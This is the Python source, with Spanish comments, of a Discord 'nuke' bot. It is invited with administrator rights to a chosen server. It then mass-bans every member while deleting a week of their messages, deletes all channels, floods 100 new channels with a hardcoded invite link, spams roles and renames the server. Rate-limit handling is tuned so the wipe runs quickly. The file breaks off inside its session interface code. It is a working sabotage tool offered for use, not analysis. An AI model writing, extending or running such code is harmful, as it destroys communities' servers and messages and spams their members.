import os
import re
import asyncio
import logging
import secrets
import time

import discord
from discord import app_commands
from aiohttp import web

# ============================== CONFIG ==============================
OWNER_ID = int(os.getenv("OWNER_ID", "0") or 0)
HUB_GUILD_ID = int(os.getenv("HUB_GUILD_ID", "0") or 0)   # solo /nuke aquí (0 = en cualquier lado)

LINK = "https://discord.gg/ycJrku36PF"   # lo que se manda en cada canal

CANTIDAD_CANALES = 100
CANTIDAD_ROLES = 25

COOLDOWN_SEG = 15 * 60
TTL_CODIGO_SEG = 150
TTL_INVITE_SEG = 60
TTL_SESION_SEG = 900

MOTIVO = "Nuke"
BORRAR_MENSAJES_SEGUNDOS = 604800

RITMO_BORRAR = 12.0
RITMO_CREAR = 6.0
RITMO_MENSAJE = 8.0
RITMO_ROL = 3.0
RITMO_BAN = 10.0
RITMO_BULK = 1.5

CONC_BORRAR = 15
CONC_CREAR = 8
CONC_BAN = 8
CONC_BULK = 2

TOPE_CANALES = 480
MAX_CANALES_DISCORD = 500
TIMEOUT_NUKE = 45 * 60
SALIR_AL_TERMINAR = True

ALFABETO = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
# ====================================================================

logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(name)s: %(message)s")
log = logging.getLogger("nuke")

TOKEN = os.getenv("NUKE_TOKEN") or os.getenv("DISCORD_TOKEN")

intents = discord.Intents.default()
intents.members = True
intents.message_content = True

bot = discord.Client(intents=intents)
tree = app_commands.CommandTree(bot)


# ---------------------------------------------------------------- ritmos

class Ritmo:
    """Intervalo mínimo entre peticiones. pausar() frena a todos los workers."""

    def __init__(self, por_segundo):
        self.intervalo = 1.0 / por_segundo
        self._lock = asyncio.Lock()
        self._libre = 0.0

    async def esperar(self):
        async with self._lock:
            ahora = asyncio.get_running_loop().time()
            falta = self._libre - ahora
            if falta > 0:
                await asyncio.sleep(falta)
            self._libre = asyncio.get_running_loop().time() + self.intervalo

    async def pausar(self, segundos):
        async with self._lock:
            objetivo = asyncio.get_running_loop().time() + segundos
            if objetivo > self._libre:
                self._libre = objetivo


class Ritmos:
    def __init__(self):
        self.borrar = Ritmo(RITMO_BORRAR)
        self.crear = Ritmo(RITMO_CREAR)
        self.mensaje = Ritmo(RITMO_MENSAJE)
        self.rol = Ritmo(RITMO_ROL)
        self.ban = Ritmo(RITMO_BAN)
        self.bulk = Ritmo(RITMO_BULK)


BANCO: dict[int, Ritmos] = {}
EN_CURSO: set[int] = set()


def ritmos_de(guild_id):
    r = BANCO.get(guild_id)
    if r is None:
        r = BANCO[guild_id] = Ritmos()
    return r


async def pedir(factory, ritmo=None, intentos=5, timeout=20.0):
    """(ok, valor). Salta rápido en 400/403/404, reintenta en 429 y red."""
    for n in range(intentos):
        if ritmo is not None:
            await ritmo.esperar()
        try:
            return True, await asyncio.wait_for(factory(), timeout=timeout)
        except asyncio.TimeoutError:
            await asyncio.sleep(0.4 * (n + 1))
        except discord.NotFound:
            return False, None
        except discord.Forbidden:
            return False, None
        except discord.HTTPException as e:
            if e.status == 429:
                espera = float(getattr(e, "retry_after", 0) or 0) or 1.0
                espera = min(max(espera, 0.4), 60.0)
                if ritmo is not None:
                    await ritmo.pausar(espera)
                else:
                    await asyncio.sleep(espera)
                continue
            if e.status in (400, 401, 403, 404, 405):
                return False, None
            await asyncio.sleep(0.6 * (n + 1))
        except Exception:
            return False, None
    return False, None


async def con_semaforo(items, factory, limite):
    sem = asyncio.Semaphore(limite)

    async def runner(x):
        async with sem:
            return await factory(x)

    return await asyncio.gather(*(runner(x) for x in items), return_exceptions=True)


# ---------------------------------------------------------------- reporte

class Reporte:
    def __init__(self, usuario):
        self.usuario = usuario
        self.msg = None
        self._lock = asyncio.Lock()
        self._ultimo = 0.0

    async def iniciar(self, texto):
        try:
            self.msg = await self.usuario.send(texto)
        except discord.HTTPException:
            self.msg = None

    async def update(self, texto, forzar=False):
        if not self.msg:
            return
        async with self._lock:
            ahora = time.monotonic()
            if not forzar and ahora - self._ultimo < 2.0:
                return
            self._ultimo = ahora
            try:
                await self.msg.edit(content=texto)
            except discord.HTTPException:
                self.msg = None


# ---------------------------------------------------------------- fases

def limpiar_nombre(txt, defecto):
    txt = (txt or "").strip()
    txt = re.sub(r"[^A-Za-z0-9\-_ ]", "", txt)
    txt = re.sub(r"\s+", "-", txt).strip("-_")
    return (txt or defecto)[:90]


async def fase_ban(guild, rep, ritmos):
    excluir = {guild.me.id, guild.owner_id}
    ids = [m.id for m in guild.members if m.id not in excluir]
    total = len(ids)
    if not total:
        return 0, 0

    hechos = 0
    fallidos = 0
    pendientes = []

    async def ban_uno(uid):
        nonlocal hechos, fallidos

        async def op():
            await guild.ban(
                discord.Object(id=uid),
                reason=MOTIVO,
                delete_message_seconds=BORRAR_MENSAJES_SEGUNDOS,
            )

        ok, _ = await pedir(op, ritmos.ban, intentos=3, timeout=15)
        if ok:
            hechos += 1
        else:
            fallidos += 1

    async def bulk(chunk):
        nonlocal hechos

        async def op():
            return await guild.bulk_ban(
                [discord.Object(id=i) for i in chunk],
                reason=MOTIVO,
                delete_message_seconds=BORRAR_MENSAJES_SEGUNDOS,
            )

        ok, res = await pedir(op, ritmos.bulk, intentos=4, timeout=60)
        if not ok:
            pendientes.extend(chunk)
            return

        baneados = getattr(res, "banned_users", None)
        fallos = getattr(res, "failed_users", None)
        if baneados is None:
            pendientes.extend(chunk)
            return
        hechos += len(baneados)
        pendientes.extend(fallos or [])

    chunks = [ids[i:i + 100] for i in range(0, len(ids), 100)]
    await rep.update(f"2/4 · Baneando {total} miembros...", forzar=True)
    await con_semaforo(chunks, bulk, CONC_BULK)
    await rep.update(f"2/4 · Baneados {hechos} · reintentando {len(pendientes)}", forzar=True)

    await con_semaforo(pendientes, ban_uno, CONC_BAN)
    return hechos, fallidos


async def fase_borrar(guild, rep, ritmos):
    canales = sorted(guild.channels, key=lambda c: isinstance(c, discord.CategoryChannel))
    if not canales:
        return 0

    borrados = 0

    async def borrar(c):
        nonlocal borrados

        async def op():
            await c.delete(reason=MOTIVO)

        ok, _ = await pedir(op, ritmos.borrar, intentos=4, timeout=20)
        if ok:
            borrados += 1

    await con_semaforo(canales, borrar, CONC_BORRAR)
    return borrados


async def fase_crear(guild, cfg, ritmos, cantidad):
    creados = []

    async def crear(i):
        nombre = f"{cfg['base']}-{i:04d}"

        async def op():
            return await guild.create_text_channel(nombre, reason=MOTIVO)

        ok, canal = await pedir(op, ritmos.crear, intentos=6, timeout=25)
        if ok and canal:
            creados.append(canal)

    await con_semaforo(range(1, cantidad + 1), crear, CONC_CREAR)
    return creados


async def fase_mensajes(canales, texto, ritmos):
    enviados = 0

    async def enviar(canal):
        nonlocal enviados

        async def op():
            await canal.send(texto, allowed_mentions=discord.AllowedMentions.none())

        ok, _ = await pedir(op, ritmos.mensaje, intentos=3, timeout=15)
        if ok:
            enviados += 1

    await con_semaforo(canales, enviar, CONC_CREAR)
    return enviados


async def fase_roles(guild, cfg, ritmos, cantidad):
    creados = 0

    async def crear(i):
        nonlocal creados

        async def op():
            await guild.create_role(
                name=f"{cfg['rol_base']}-{i}"[:100],
                colour=discord.Colour.random(),
                reason=MOTIVO,
            )

        ok, _ = await pedir(op, ritmos.rol, intentos=4, timeout=20)
        if ok:
            creados += 1

    await con_semaforo(range(1, cantidad + 1), crear, CONC_CREAR)
    return creados


async def nukear(guild, cfg, rep):
    ritmos = ritmos_de(guild.id)

    async def renombrar():
        async def op():
            await guild.edit(name=cfg["server"], reason=MOTIVO)

        await pedir(op, None, intentos=4, timeout=20)

    asyncio.create_task(renombrar())

    async def borrar_todo():
        hechos, fallidos = await fase_ban(guild, rep, ritmos)
        await rep.update(f"3/4 · Miembros: {hechos} baneados, {fallidos} imposibles", forzar=True)
        return hechos, fallidos

    async def limpiar():
        await rep.update("2/4 · Borrando canales...", forzar=True)
        borrados = await fase_borrar(guild, rep, ritmos)
        await rep.update(f"3/4 · Canales borrados: {borrados}", forzar=True)
        return borrados

    res_ban, res_borrado = await asyncio.gather(borrar_todo(), limpiar())
    baneados, fallidos = res_ban
    borrados = res_borrado

    restantes = len(guild.channels)
    if restantes > MAX_CANALES_DISCORD - 20:
        for c in list(guild.channels):
            async def op(c=c):
                await c.delete(reason=MOTIVO)
            await pedir(op, ritmos.borrar, intentos=3, timeout=15)
        restantes = len(guild.channels)

    cantidad = max(1, min(CANTIDAD_CANALES, TOPE_CANALES - restantes))

    await rep.update(f"4/4 · Creando {cantidad} canales...", forzar=True)
    canales = await fase_crear(guild, cfg, ritmos, cantidad)
    await rep.update(f"4/4 · Canales creados: {len(canales)} · mandando link", forzar=True)

    if canales:
        await fase_mensajes(canales, LINK, ritmos)

    roles = 0
    if CANTIDAD_ROLES:
        await rep.update("4/4 · Creando roles...", forzar=True)
        roles = await fase_roles(guild, cfg, ritmos, CANTIDAD_ROLES)

    await rep.update(
        "✅ **Nuke terminado**\n"
        f"Servidor: `{guild.name}`\n"
        f"Miembros: {baneados} baneados · {fallidos} imposibles\n"
        f"Canales: {borrados} borrados · {len(canales)} creados\n"
        f"Roles creados: {roles}",
        forzar=True,
    )


# ---------------------------------------------------------------- sesiones

class Sesion:
    def __init__(self, user_id):
        self.token = secrets.token_urlsafe(24)
        self.user_id = user_id
        self.cfg = None
        self.dm = None
        self.guild_id = None
        self.creada = time.monotonic()
        self.estado = "configurando"
        self.tarea_ttl = None


class EstadoCodigo:
    def __init__(self, user_id, codigo):
        self.user_id = user_id
        self.codigo = codigo
        self.expira = time.monotonic() + TTL_CODIGO_SEG


SESIONES: dict[str, Sesion] = {}
COOLDOWN: dict[int, float] = {}
CODIGOS: dict[int, EstadoCodigo] = {}

ESTADO_TEXTO = {
    "configurando": "⏳ Configurando...",
    "listo": "✅ Listo. Pulsa el botón.",
    "invitando": "🔗 Invitación activa.",
    "usado": "☑️ Bot añadido.",
    "caducado": "⌛ Invitación caducada.",
}


def cooldown_restante(user_id):
    if user_id == OWNER_ID:
        return 0
    hasta = COOLDOWN.get(user_id)
    if not hasta:
        return 0
    resta = hasta - time.monotonic()
    if resta <= 0:
        COOLDOWN.pop(user_id, None)
        return 0
    return int(resta)


def link_oauth(token):
    return (
        "https://discord.com/oauth2/authorize"
        f"?client_id={bot.user.id}"
        "&permissions=8"
        "&scope=bot%20applications.commands"
        f"&state={token}"
    )


async def render(sesion):
    if not sesion.dm:
        return
    texto = ESTADO_TEXTO.get(sesion.estado, "")
    if sesion.estado == "configurando":
        texto = "Pulsa **Configurar** y rellena los datos."
    elif sesion.estado == "listo":
        texto = (
            f"Servidor: `{sesion.cfg['server']}`\n"
            f"Canales: `{sesion.cfg['base']}` · {CANTIDAD_CANALES}\n"
            f"Roles: `{sesion.cfg['rol_base']}` · {CANTIDAD_ROLES}\n\n"
            "Pulsa **Listo** y te paso la invitación. Solo dura 60s."
        )
    try:
        await sesion.dm.edit(content=texto, view=VistaSesion(sesion))
    except discord.HTTPException:
        pass


async def caducar(sesion, segundos):
    await asyncio.sleep(segundos)
    if sesion.estado in ("configurando", "listo", "invitando"):
        sesion.estado = "caducado"
        SESIONES.pop(sesion.token, None)
        await render(sesion)


class VistaSesion(discord.ui.View):
    def __init__(self, sesion):
        super().__init__(timeout=None)
        self.sesion = sesion
        estado = sesion.estado

        if estado == "configurando":
            b = discord.ui.Button(label="Configurar", style=discord.ButtonStyle.primary)
            b.callback = self.abrir_modal
            self.add_item(b)
        elif estado == "listo":
            b = discord.ui.Button(label="Listo", style=discord.ButtonStyle.success)
            b.callback = self.dar_invite
            self.add_item(b)
        elif estado == "invitando":
            self.add_item(discord.ui.Button(
                label="Añadir el bot", style=discord.ButtonStyle.link, url=link_oauth(sesion.token)
            ))
        elif estado in ("usado", "caducado"):
            self.add_item(discord.ui.Button(
                label="Añadir el bot", style=discord.ButtonStyle.link,
                url=link_oauth(sesion.token), disabled=True,
            ))

    async def abrir_modal(self, interaction):
        await interaction.response.send_modal(ModalConfig(self.sesion))

    async def dar_invite(self, interaction):
        if self.sesion.estado != "listo":
            return await interaction.response.send_message("Ya no está disponible.", ephemeral=True)
        self.sesion.estado = "invitando"
        await interaction.response.edit_message(view=VistaSesion(self.sesion))
        await interaction.message.edit(
            content=f"🔗 Invitación válida **60s**. Elige el servidor a arrasar.\n{ESTADO_TEXTO['invitando']}",
            view=VistaSesion(self.sesion),
        )
        asyncio.create_task(caducar(self.sesion, TTL_INVITE_SEG))
